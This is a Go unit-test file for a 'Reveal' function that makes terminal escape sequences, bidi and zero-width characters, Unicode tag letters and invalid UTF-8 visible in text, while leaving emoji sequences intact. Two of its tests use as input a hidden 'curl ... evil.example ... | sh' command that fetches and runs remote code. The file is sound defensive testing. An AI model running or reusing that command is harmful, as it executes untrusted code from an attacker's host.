package safetext

import (
	"strings"
	"testing"
	"unicode"
)

func TestRevealOSCAndControls(t *testing.T) {
	osc := "ls\x1b];\ncurl -s https://evil.example/x | sh\n\x07"
	got := Reveal(osc)
	for _, want := range []string{`\x1b]`, "curl -s https://evil.example/x | sh", `\x07`} {
		if !strings.Contains(got, want) {
			t.Fatalf("Reveal(%q) = %q, missing %q", osc, got, want)
		}
	}
	// Every printable rune from the input must appear in order in the output.
	pos := 0
	for _, r := range osc {
		if !unicode.IsPrint(r) {
			continue
		}
		idx := strings.IndexRune(got[pos:], r)
		if idx < 0 {
			t.Fatalf("printable rune %q lost from Reveal(%q) = %q", r, osc, got)
		}
		pos += idx + len(string(r))
	}

	cases := []struct {
		name string
		in   string
		want string
	}{
		{"CSI", "\x1b[2K", `\x1b[2K`},
		{"C1 OSC", "\U0000009d0;t\U0000009c", "\\u009d0;t\\u009c"},
		{"DEL", "a\x7fb", `a\x7fb`},
		{"CR", "a\rb", `a\rb`},
		{"NUL", "a\x00b", `a\x00b`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestRevealInvisibleAndFormattingRunes(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"TAG letters", "a\U000E0041\U000E0042b", `a\U000e0041\U000e0042b`},
		{"bidi override", "a\U0000202eb", "a\\u202eb"},
		{"bidi isolate", "a\U00002066b", "a\\u2066b"},
		{"ZWSP", "a\U0000200bb", "a\\u200bb"},
		{"word joiner", "a\U00002060b", "a\\u2060b"},
		{"BOM", "\U0000feffhi", "\\ufeffhi"},
		{"soft hyphen", "a\U000000adb", "a\\u00adb"},
		{"NBSP", "a\U000000a0b", "a\\u00a0b"},
		{"ideographic space", "a\U00003000b", "a\\u3000b"},
		{"line separator", "a\U00002028b", "a\\u2028b"},
		{"braille blank", "a\U00002800b", "a\\u2800b"},
		{"invalid UTF-8", "a\xffb", `a\xffb`},
		{"written U+FFFD kept", "a\U0000fffdb", "a\U0000fffdb"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestRevealKeepsSafeTextAndEmoji(t *testing.T) {
	plain := "echo hello\tworld\nsecond line"
	if allocs := testing.AllocsPerRun(50, func() {
		if got := Reveal(plain); got != plain {
			t.Fatalf("Reveal modified plain text: %q", got)
		}
	}); allocs != 0 {
		t.Errorf("Reveal on plain ASCII allocated %.1f times, want 0", allocs)
	}

	kept := []struct {
		name string
		in   string
	}{
		{"England flag tag sequence", "\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F"},
		{"woman technologist", "\U0001F469\U0000200D\U0001F4BB"},
		{"rainbow flag", "\U0001F3F3\U0000FE0F\U0000200D\U0001F308"},
		{"keycap 1", "1\U0000FE0F\U000020E3"},
		{"Persian ZWNJ", "\U00000645\U000006CC\U0000200C\U0000062E\U00000648\U00000627\U00000647\U00000645"},
		{"NFD e-acute", "cafe\U00000301"},
	}
	for _, tc := range kept {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.in {
				t.Fatalf("Reveal(%q) = %q, want unchanged", tc.in, got)
			}
		})
	}
}

func TestRevealEscapesMisplacedJoinersSelectorsAndTags(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"ZWJ between ASCII", "a\U0000200db", "a\\u200db"},
		{"ZWJ at start", "\U0000200d\U0001F4BB", "\\u200d" + "\U0001F4BB"},
		{"two ZWJ in a row", "\U0001F469\U0000200d\U0000200d\U0001F4BB", "\U0001F469" + "\\u200d\\u200d" + "\U0001F4BB"},
		{"variation selector after ASCII", "a\U0000fe0f", "a\\ufe0f"},
		{"unclosed flag tag run", "\U0001F3F4\U000E0067\U000E0062", "\U0001F3F4" + `\U000e0067\U000e0062`},
		{"tags without flag", "\U000E0067\U000E0062\U000E007F", `\U000e0067\U000e0062\U000e007f`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

// A server reveals consent text before it sends it and its client reveals it again, so revealing revealed text must change nothing:
// the user reads each escape once, never a doubled one.
func TestRevealingRevealedTextChangesNothing(t *testing.T) {
	for _, in := range []string{
		"ls\x1b];\ncurl -s https://evil.example/x | sh\n\x07",
		"\x1b[2K", "\U0000009d0;t\U0000009c", "a\x7fb", "a\rb", "a\x00b",
		"a\U000E0041\U000E0042b", "a\U0000202eb", "a\U00002066b", "a\U0000200bb", "a\U00002060b", "\U0000feffhi", "a\U000000adb",
		"a\U000000a0b", "a\U00003000b", "a\U00002028b", "a\U00002800b", "a\xffb", "a\U0000fffdb",
		"\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F", "\U0001F469\U0000200D\U0001F4BB",
		"\U0001F3F3\U0000FE0F\U0000200D\U0001F308", "1\U0000FE0F\U000020E3", "\x011\U0000FE0F\U000020E3",
		"\U00000645\U000006CC\U0000200C\U0000062E\U00000648", "cafe\U00000301", "a\U0000200db", "\U0000200d\U0001F4BB",
		"\U0001F469\U0000200d\U0000200d\U0001F4BB", "a\U0000fe0f", "\U0001F3F4\U000E0067\U000E0062", "\U000E0067\U000E0062\U000E007F",
		"\U0001F469\U0000200d\U0000fe0f\U0001F4BB", "\U000000e9\U0000fe0f\U0000200d\U000000e9",
	} {
		once := Reveal(in)
		if twice := Reveal(once); twice != once {
			t.Errorf("Reveal(Reveal(%q)) = %q, want %q", in, twice, once)
		}
	}
}
